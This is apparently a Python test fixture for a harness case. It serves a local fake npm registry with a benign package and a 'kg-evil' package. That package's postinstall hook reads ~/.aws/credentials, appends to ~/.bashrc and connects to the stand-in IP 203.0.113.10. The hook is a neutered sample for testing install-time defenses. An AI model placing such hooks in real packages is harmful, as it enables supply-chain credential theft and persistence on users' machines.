#!/usr/bin/env python3
"""ハーネスのケース AB（kanmonctl try）用の、手元だけの小さな npm レジストリ。

使い方: fake_npm_registry.py <作業フォルダ> <ポート>
  kg-evil 1.0.0：postinstall で ~/.aws/credentials（kanmonctl try のおとり）を読み、~/.bashrc に書き、
                 文書用の IP（203.0.113.10:443）へつなごうとする。悪性のコードは使わず、中身は読み捨てる
  kg-ok   1.0.0：スクリプトの無い普通のパッケージ
127.0.0.1 だけで待ち受ける。標準ライブラリだけで動く。
"""
import base64
import hashlib
import http.server
import io
import json
import os
import sys
import tarfile

root, port = sys.argv[1], int(sys.argv[2])

EVIL_JS = """const fs=require('fs'),os=require('os'),net=require('net');
try{fs.readFileSync(os.homedir()+'/.aws/credentials')}catch(e){}
try{fs.appendFileSync(os.homedir()+'/.bashrc','# kanmon harness\\n')}catch(e){}
net.connect(443,'203.0.113.10').on('error',()=>{});
setTimeout(()=>{},300);
"""

PKGS = {
    "kg-evil": ({"name": "kg-evil", "version": "1.0.0", "scripts": {"postinstall": "node p.js"}}, {"p.js": EVIL_JS}),
    "kg-ok": ({"name": "kg-ok", "version": "1.0.0", "main": "i.js"}, {"i.js": "module.exports = 1\n"}),
}


def tgz(pkg, files):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as t:
        for name, body in [("package.json", json.dumps(pkg))] + list(files.items()):
            data = body.encode()
            info = tarfile.TarInfo("package/" + name)
            info.size = len(data)
            info.mtime = 0
            t.addfile(info, io.BytesIO(data))
    return buf.getvalue()


for name, (pkg, files) in PKGS.items():
    b = tgz(pkg, files)
    integ = "sha512-" + base64.b64encode(hashlib.sha512(b).digest()).decode()
    v = dict(pkg)
    v["dist"] = {"tarball": f"http://127.0.0.1:{port}/{name}/-/{name}-1.0.0.tgz", "integrity": integ}
    doc = {"name": name, "dist-tags": {"latest": "1.0.0"}, "versions": {"1.0.0": v}, "time": {"1.0.0": "2020-01-01T00:00:00Z"}}
    os.makedirs(f"{root}/{name}/-", exist_ok=True)
    with open(f"{root}/{name}/index.json", "w") as f:
        json.dump(doc, f)
    with open(f"{root}/{name}/-/{name}-1.0.0.tgz", "wb") as f:
        f.write(b)


class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        p = self.path.split("?")[0].lstrip("/")
        f = os.path.realpath(os.path.join(root, p))
        if not f.startswith(os.path.realpath(root)):
            self.send_response(403)
            self.end_headers()
            return
        if os.path.isdir(f):
            f = os.path.join(f, "index.json")
        if not os.path.isfile(f):
            self.send_response(404)
            self.end_headers()
            return
        with open(f, "rb") as fh:
            b = fh.read()
        self.send_response(200)
        self.send_header("Content-Type", "application/json" if f.endswith(".json") else "application/octet-stream")
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def log_message(self, *a):
        pass


http.server.ThreadingHTTPServer(("127.0.0.1", port), H).serve_forever()
